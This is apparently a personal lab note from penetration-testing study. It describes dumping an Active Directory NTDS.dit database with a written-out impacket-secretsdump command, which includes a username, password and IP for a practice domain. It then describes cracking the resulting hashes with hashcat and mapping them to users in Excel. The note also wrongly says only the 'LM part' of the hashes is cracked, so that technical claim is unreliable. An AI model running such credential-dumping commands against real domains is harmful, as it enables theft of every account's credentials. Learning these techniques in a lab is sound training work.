# Dumping the NTDS.dit

A database use to store AD data like:

- User Information
- Group information
- Security Descriptors
- Passwords and hashes.

```bash
impacket-secretsdump MARVEL.local/hawkeye:'Password1@'@192.168.137.136 -just-dc-ntlm
```

![image.png](Dumping%20the%20NTDS%20dit/image.png)

**We can crack the Hashes only the LM part of the NTLM hashes that is divided by “:”**

We can use excel to divide by columns the hashes, then save the file in kali for hashcat to try to break the hashes and we can do again in excel with the hacked hashes a XLookup to tight it to the users. Always convert the data of the password to text in excel. 

![image.png](Dumping%20the%20NTDS%20dit/image%201.png)

![image.png](Dumping%20the%20NTDS%20dit/image%202.png)

![image.png](Dumping%20the%20NTDS%20dit/image%203.png)